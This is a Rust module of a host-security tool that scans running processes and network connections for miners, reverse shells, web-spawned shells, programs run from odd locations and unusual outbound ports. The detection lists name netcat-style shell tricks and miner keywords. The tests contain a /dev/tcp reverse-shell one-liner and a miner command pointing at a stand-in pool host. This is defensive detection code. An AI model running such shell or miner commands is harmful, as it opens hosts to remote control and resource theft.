//! Process and network anomalies: look at what is running and connected right now and say what looks wrong,
//! with the evidence for every claim (not a score).
//!
//! It only reads `/proc` and `ss`. It kills nothing and blocks nothing. A detection is a reason to look, never
//! proof: a developer may run a program from /tmp on purpose. The rules are small and listed in `analyze`:
//! programs started from a folder anyone can write to or from memory only, a web server or PHP process that
//! started a shell, a shell whose input or output is a network connection (reverse shell), miner names and
//! pool addresses, and outbound connections to ports that ordinary software does not use.

use std::collections::BTreeSet;
use std::net::IpAddr;

use serde::{Deserialize, Serialize};

use crate::alerts::Alert;
use crate::sanitize;

const DIR: &str = "/var/lib/guard/anomaly";
const WRITABLE: &[&str] = &["/tmp/", "/var/tmp/", "/dev/shm/", "/run/shm/"];
const SHELLS: &[&str] = &[
    "sh", "bash", "dash", "zsh", "ash", "ksh", "csh", "tcsh", "fish",
];
const WEB: &[&str] = &[
    "nginx", "apache2", "httpd", "php-fpm", "php-fpm8", "php-cgi", "php", "lighttpd", "caddy",
    "tomcat",
];
const MINER_WORDS: &[&str] = &[
    "xmrig",
    "minerd",
    "cpuminer",
    "ccminer",
    "cgminer",
    "stratum+tcp",
    "stratum+ssl",
    "--donate-level",
    "randomx",
];
const MINER_PORTS: &[u16] = &[3333, 4444, 5555, 7777, 14444, 14433, 45700, 9999];
const COMMON_PORTS: &[u16] = &[
    20, 21, 22, 25, 43, 53, 80, 110, 123, 143, 389, 443, 465, 563, 587, 636, 853, 873, 993, 995,
    2049, 3306, 5432, 6379, 8080, 8443, 9418, 11371,
];
const INTERPRETERS: &[&str] = &[
    "python", "python3", "perl", "php", "ruby", "node", "nc", "ncat", "netcat", "socat", "lua",
];

/// One running program as read from /proc.
#[derive(Debug, Clone, Default, PartialEq, Eq)]
pub struct Proc {
    pub pid: u32,
    pub ppid: u32,
    pub uid: u32,
    pub name: String,
    pub exe: String,
    pub cmd: String,
    pub fd0: String,
    pub fd1: String,
}

/// One established outbound TCP connection.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct Conn {
    pub remote: IpAddr,
    pub port: u16,
    pub pid: u32,
    pub name: String,
}

/// One finding with its evidence.
#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct Detection {
    pub kind: String,
    pub severity: String,
    pub title: String,
    pub why: String,
    pub evidence: Vec<String>,
}

/// The saved result of a look.
#[derive(Debug, Clone, Default, PartialEq, Eq, Serialize, Deserialize)]
pub struct Report {
    pub time: u64,
    pub processes: usize,
    pub connections: usize,
    pub detections: Vec<Detection>,
}

fn is_shell(name: &str) -> bool {
    SHELLS.contains(&name)
}

fn is_socket(fd: &str) -> bool {
    fd.starts_with("socket:")
}

fn line(p: &Proc) -> String {
    format!(
        "pid {} user {} program {} command: {}",
        p.pid,
        p.uid,
        sanitize::clean(&p.exe),
        sanitize::clean(&p.cmd)
    )
}

fn private(ip: IpAddr) -> bool {
    match ip {
        IpAddr::V4(a) => {
            a.is_loopback() || a.is_private() || a.is_link_local() || a.is_unspecified()
        }
        IpAddr::V6(a) => {
            a.is_loopback()
                || (a.segments()[0] & 0xfe00) == 0xfc00
                || (a.segments()[0] & 0xffc0) == 0xfe80
                || a.is_unspecified()
        }
    }
}

fn det(kind: &str, sev: &str, title: String, why: &str, evidence: Vec<String>) -> Detection {
    Detection {
        kind: kind.into(),
        severity: sev.into(),
        title,
        why: why.into(),
        evidence,
    }
}

/// Every rule, over the programs and connections given. Worst first.
#[must_use]
pub fn analyze(procs: &[Proc], conns: &[Conn]) -> Vec<Detection> {
    let mut out = Vec::new();
    let by_pid = |pid: u32| procs.iter().find(|p| p.pid == pid);
    for p in procs {
        let lower = p.cmd.to_lowercase();
        // Miners by name or pool address.
        if let Some(w) = MINER_WORDS
            .iter()
            .find(|w| lower.contains(*w) || p.name.to_lowercase().contains(*w))
        {
            out.push(det(
                "miner",
                "high",
                format!("Looks like a crypto miner: {}", sanitize::clean(&p.name)),
                "Its name or command line contains a word used by mining software.",
                vec![format!("matched word: {w}"), line(p)],
            ));
        }
        // Reverse shell: a shell whose input or output is a network socket, or a known one-liner.
        let sock = is_socket(&p.fd0) || is_socket(&p.fd1);
        if is_shell(&p.name) && sock {
            out.push(det(
                "reverse-shell",
                "high",
                format!("A shell is wired to a network connection (pid {})", p.pid),
                "A normal shell talks to a terminal. This one reads or writes a socket, which is how a reverse shell works.",
                vec![format!("input: {}", p.fd0), format!("output: {}", p.fd1), line(p)],
            ));
        } else if lower.contains("/dev/tcp/")
            || ((lower.contains(" -e /bin/")
                || lower.contains(" -e sh")
                || lower.contains(" -e bash"))
                && ["nc", "ncat", "netcat"].contains(&p.name.as_str()))
            || (lower.contains("mkfifo") && lower.contains("nc "))
        {
            out.push(det(
                "reverse-shell",
                "high",
                format!("A command that opens a remote shell (pid {})", p.pid),
                "The command line is a known way to hand a shell to another machine.",
                vec![line(p)],
            ));
        }
        // Started from a folder anyone can write to, or only from memory.
        if WRITABLE.iter().any(|w| p.exe.starts_with(w))
            || p.exe.starts_with("/memfd:")
            || p.exe.contains("/memfd:")
        {
            let mem = p.exe.contains("memfd:");
            out.push(det(
                "odd-location",
                if mem { "high" } else { "medium" },
                format!(
                    "A program runs from {} (pid {})",
                    if mem { "memory only" } else { "a folder anyone can write to" },
                    p.pid
                ),
                "Software installed on purpose lives in /usr, /opt or /srv. Attackers drop programs in /tmp and /dev/shm. A developer may do this on purpose.",
                vec![line(p)],
            ));
        } else if (p.exe.starts_with("/home/") || p.exe.starts_with("/root/"))
            && p.exe.contains("/.")
        {
            out.push(det(
                "odd-location",
                "medium",
                format!("A program runs from a hidden folder (pid {})", p.pid),
                "A program started from a folder whose name begins with a dot is hidden from a normal file listing.",
                vec![line(p)],
            ));
        }
        // A web server or PHP process that started a shell or a download tool.
        if let Some(par) = by_pid(p.ppid) {
            let pn = par.name.as_str();
            if WEB.iter().any(|w| pn == *w || pn.starts_with(w))
                && (is_shell(&p.name)
                    || ["nc", "ncat", "netcat", "socat"].contains(&p.name.as_str()))
            {
                out.push(det(
                    "web-spawned-shell",
                    if sock { "high" } else { "medium" },
                    format!("{} started {} (pid {})", sanitize::clean(pn), sanitize::clean(&p.name), p.pid),
                    "A web server almost never needs a shell. A web shell uploaded to the site does exactly this.",
                    vec![format!("parent: {}", line(par)), format!("child: {}", line(p))],
                ));
            }
        }
    }
    // Outbound connections.
    for c in conns {
        if private(c.remote) {
            continue;
        }
        let who = by_pid(c.pid);
        let cmd = who.map_or(String::new(), line);
        let ev = vec![
            format!(
                "connection to {} port {} by {} (pid {})",
                c.remote,
                c.port,
                sanitize::clean(&c.name),
                c.pid
            ),
            cmd,
        ];
        if MINER_PORTS.contains(&c.port) && !["sshd", "nginx", "apache2"].contains(&c.name.as_str())
        {
            out.push(det(
                "outbound",
                "medium",
                format!("{} connects to port {} (a common mining pool port)", sanitize::clean(&c.name), c.port),
                "Mining pools listen on ports like 3333, 4444 and 14444. Other software seldom uses them.",
                ev,
            ));
        } else if !COMMON_PORTS.contains(&c.port)
            && (INTERPRETERS.contains(&c.name.as_str()) || is_shell(&c.name))
        {
            out.push(det(
                "outbound",
                "medium",
                format!("{} connects out to port {} (pid {})", sanitize::clean(&c.name), c.port, c.pid),
                "A script or shell talking to an unusual port on the internet can be a backdoor or a data upload.",
                ev,
            ));
        } else if !COMMON_PORTS.contains(&c.port)
            && c.port > 1024
            && c.port != 0
            && !matches!(c.name.as_str(), "sshd")
            && out
                .iter()
                .filter(|d| d.kind == "outbound" && d.severity == "low")
                .count()
                < 10
        {
            out.push(det(
                "outbound",
                "low",
                format!("{} connects out to an unusual port {} (pid {})", sanitize::clean(&c.name), c.port, c.pid),
                "Most software uses a few well-known ports. This may be normal for the program; check that you know it.",
                ev,
            ));
        }
    }
    // De-duplicate the same title+evidence and sort worst first.
    let mut seen = BTreeSet::new();
    out.retain(|d| seen.insert((d.kind.clone(), d.title.clone())));
    let rank = |s: &str| match s {
        "high" => 0,
        "medium" => 1,
        _ => 2,
    };
    out.sort_by_key(|d| rank(&d.severity));
    out
}

/// Parses `ss -tnp state established` text.
#[must_use]
pub fn parse_conns(text: &str) -> Vec<Conn> {
    let mut v = Vec::new();
    for l in text.lines() {
        let f: Vec<&str> = l.split_whitespace().collect();
        if f.len() < 4 {
            continue;
        }
        let Some((ip, port)) = f[3].rsplit_once(':') else {
            continue;
        };
        let (Ok(ip), Ok(port)) = (
            ip.trim_matches(|c| c == '[' || c == ']').parse::<IpAddr>(),
            port.parse::<u16>(),
        ) else {
            continue;
        };
        let rest = f.get(4..).map_or(String::new(), |x| x.join(" "));
        let name = rest
            .split("((\"")
            .nth(1)
            .and_then(|s| s.split('"').next())
            .unwrap_or("")
            .to_owned();
        let pid = rest
            .split("pid=")
            .nth(1)
            .and_then(|s| s.split(|c: char| !c.is_ascii_digit()).next())
            .and_then(|s| s.parse().ok())
            .unwrap_or(0);
        v.push(Conn {
            remote: ip,
            port,
            pid,
            name,
        });
    }
    v
}

fn read_proc(pid: u32) -> Option<Proc> {
    let d = format!("/proc/{pid}");
    let status = std::fs::read_to_string(format!("{d}/status")).ok()?;
    let field = |k: &str| {
        status
            .lines()
            .find_map(|l| l.strip_prefix(k))
            .map(str::trim)
            .map(str::to_owned)
    };
    let name = field("Name:")?;
    let ppid = field("PPid:")?.parse().ok()?;
    let uid = field("Uid:")?.split_whitespace().next()?.parse().ok()?;
    let cmd = std::fs::read(format!("{d}/cmdline"))
        .map(|b| {
            String::from_utf8_lossy(&b)
                .replace('\0', " ")
                .trim()
                .chars()
                .take(300)
                .collect::<String>()
        })
        .unwrap_or_default();
    let link = |p: String| {
        std::fs::read_link(p)
            .map(|x| x.to_string_lossy().into_owned())
            .unwrap_or_default()
    };
    Some(Proc {
        pid,
        ppid,
        uid,
        name,
        exe: link(format!("{d}/exe")),
        cmd,
        fd0: link(format!("{d}/fd/0")),
        fd1: link(format!("{d}/fd/1")),
    })
}

fn processes() -> Vec<Proc> {
    let mut v = Vec::new();
    if let Ok(rd) = std::fs::read_dir("/proc") {
        for e in rd.flatten() {
            let pid = e.file_name().to_str().and_then(|s| s.parse::<u32>().ok());
            if let Some(p) = pid.and_then(read_proc) {
                v.push(p);
            }
        }
    }
    v
}

fn now_secs() -> u64 {
    std::time::SystemTime::now()
        .duration_since(std::time::UNIX_EPOCH)
        .map_or(0, |d| d.as_secs())
}

/// Looks now and saves the result.
pub fn scan() -> Report {
    let procs = processes();
    let conns = parse_conns(&crate::panic::capture(
        "ss",
        &["-tnpH", "state", "established"],
        20,
    ));
    let r = Report {
        time: now_secs(),
        processes: procs.len(),
        connections: conns.len(),
        detections: analyze(&procs, &conns),
    };
    save(&r);
    r
}

fn save(r: &Report) {
    use std::os::unix::fs::{DirBuilderExt, OpenOptionsExt};
    let _ = std::fs::DirBuilder::new()
        .recursive(true)
        .mode(0o700)
        .create(DIR);
    if let Ok(j) = serde_json::to_string(r) {
        let p = format!("{DIR}/last.json");
        let tmp = format!("{p}.tmp");
        let _ = std::fs::remove_file(&tmp);
        if std::fs::OpenOptions::new()
            .write(true)
            .create_new(true)
            .mode(0o600)
            .open(&tmp)
            .and_then(|mut f| std::io::Write::write_all(&mut f, j.as_bytes()))
            .is_ok()
        {
            let _ = std::fs::rename(&tmp, &p);
        }
    }
}

/// The last saved look.
#[must_use]
pub fn last() -> Option<Report> {
    serde_json::from_slice(&std::fs::read(format!("{DIR}/last.json")).ok()?).ok()
}

/// For `guard watch`: looks at most hourly, alerts once for each new high or medium detection.
#[must_use]
pub fn due(alert_on: bool) -> Option<Alert> {
    if !alert_on {
        return None;
    }
    let now = now_secs();
    if last().is_some_and(|r| now.saturating_sub(r.time) < 3600) {
        return None;
    }
    let r = scan();
    let keys: BTreeSet<String> = r
        .detections
        .iter()
        .filter(|d| d.severity != "low")
        .map(|d| format!("{}|{}", d.kind, d.title))
        .collect();
    let path = format!("{DIR}/alerted");
    let known: BTreeSet<String> = std::fs::read_to_string(&path)
        .unwrap_or_default()
        .lines()
        .map(str::to_owned)
        .collect();
    let fresh: Vec<&String> = keys.difference(&known).collect();
    let _ = std::fs::write(&path, keys.iter().cloned().collect::<Vec<_>>().join("\n"));
    if fresh.is_empty() {
        return None;
    }
    let titles: Vec<String> = r
        .detections
        .iter()
        .filter(|d| {
            fresh
                .iter()
                .any(|k| **k == format!("{}|{}", d.kind, d.title))
        })
        .take(3)
        .map(|d| d.title.clone())
        .collect();
    Some(Alert {
        title: "Something unusual is running".into(),
        body: format!(
            "{}. Open the Activity page for the evidence. Nothing was stopped.",
            titles.join("; ")
        ),
    })
}

/// `sudo guard anomaly scan [--json] | last [--json]`.
pub fn cli(args: &[String]) -> anyhow::Result<u8> {
    let a: Vec<&str> = args.iter().map(String::as_str).collect();
    match a.as_slice() {
        ["scan", rest @ ..] | ["last", rest @ ..] if rest.iter().all(|x| *x == "--json") => {
            let rep = if a[0] == "scan" { Some(scan()) } else { last() };
            if rest.contains(&"--json") {
                println!("{}", serde_json::to_string(&rep)?);
            } else if let Some(r) = rep {
                println!(
                    "{} programs and {} connections looked at, {} detections",
                    r.processes,
                    r.connections,
                    r.detections.len()
                );
                for d in &r.detections {
                    println!("[{}] {}\n  {}", d.severity, d.title, d.why);
                    for e in &d.evidence {
                        println!("    {e}");
                    }
                }
            } else {
                println!("Not looked yet.");
            }
            Ok(0)
        }
        _ => anyhow::bail!("usage: guard anomaly scan [--json] | last [--json]"),
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn p(pid: u32, ppid: u32, name: &str, exe: &str, cmd: &str) -> Proc {
        Proc {
            pid,
            ppid,
            uid: 33,
            name: name.into(),
            exe: exe.into(),
            cmd: cmd.into(),
            fd0: "/dev/null".into(),
            fd1: "/dev/null".into(),
        }
    }

    fn kinds(d: &[Detection]) -> Vec<(&str, &str)> {
        d.iter()
            .map(|x| (x.kind.as_str(), x.severity.as_str()))
            .collect()
    }

    #[test]
    fn quiet_servers_show_nothing() {
        let procs = [
            p(1, 0, "systemd", "/usr/lib/systemd/systemd", "/sbin/init"),
            p(2, 1, "sshd", "/usr/sbin/sshd", "sshd -D"),
            p(3, 2, "bash", "/usr/bin/bash", "-bash"),
        ];
        assert!(analyze(&procs, &[]).is_empty());
    }

    #[test]
    fn a_program_in_tmp_and_a_miner_name_show_their_evidence() {
        let procs = [p(
            9,
            1,
            "kworkerds",
            "/tmp/.x/kworkerds",
            "/tmp/.x/kworkerds --donate-level 1 -o stratum+tcp://pool.example:3333",
        )];
        let d = analyze(&procs, &[]);
        assert_eq!(
            kinds(&d),
            vec![("miner", "high"), ("odd-location", "medium")]
        );
        assert!(
            d[0].evidence.iter().any(|e| e.contains("--donate-level"))
                && d[0].evidence.iter().any(|e| e.contains("pid 9"))
        );
    }

    #[test]
    fn a_shell_on_a_socket_and_a_web_server_child_shell_are_high_and_medium() {
        let mut sh = p(20, 10, "sh", "/usr/bin/dash", "sh -c id");
        let web = p(
            10,
            1,
            "php-fpm8.2",
            "/usr/sbin/php-fpm8.2",
            "php-fpm: pool www",
        );
        let d = analyze(&[web.clone(), sh.clone()], &[]);
        assert_eq!(kinds(&d), vec![("web-spawned-shell", "medium")]);
        sh.fd0 = "socket:[12345]".into();
        sh.fd1 = "socket:[12345]".into();
        let d = analyze(&[web, sh], &[]);
        assert_eq!(
            kinds(&d),
            vec![("reverse-shell", "high"), ("web-spawned-shell", "high")]
        );
        assert!(d[0].evidence[0].contains("socket:[12345]"));
        let one = analyze(
            &[p(
                5,
                1,
                "bash",
                "/usr/bin/bash",
                "bash -c exec 5<>/dev/tcp/203.0.113.9/4444",
            )],
            &[],
        );
        assert_eq!(kinds(&one), vec![("reverse-shell", "high")]);
    }

    #[test]
    fn outbound_connections_ignore_private_and_common_ports_and_name_the_program() {
        let procs = [
            p(30, 1, "python3", "/usr/bin/python3", "python3 job.py"),
            p(31, 1, "curl", "/usr/bin/curl", "curl https://x"),
        ];
        let text = "0 0 10.0.0.5:5000 203.0.113.9:4444 users:((\"python3\",pid=30,fd=3))\n0 0 10.0.0.5:5001 203.0.113.10:443 users:((\"curl\",pid=31,fd=3))\n0 0 10.0.0.5:5002 192.168.1.5:9999 users:((\"python3\",pid=30,fd=4))\n0 0 10.0.0.5:5003 [2001:db8::1]:31337 users:((\"python3\",pid=30,fd=5))\n";
        let c = parse_conns(text);
        assert_eq!(c.len(), 4);
        assert_eq!(
            c[0],
            Conn {
                remote: "203.0.113.9".parse().unwrap(),
                port: 4444,
                pid: 30,
                name: "python3".into()
            }
        );
        let d = analyze(&procs, &c);
        assert_eq!(d.len(), 2, "{d:?}");
        assert!(
            d.iter()
                .all(|x| x.kind == "outbound" && x.severity == "medium")
        );
        assert!(
            d[0].evidence[0].contains("203.0.113.9 port 4444 by python3 (pid 30)")
                && d[0].evidence[1].contains("job.py")
        );
    }
}
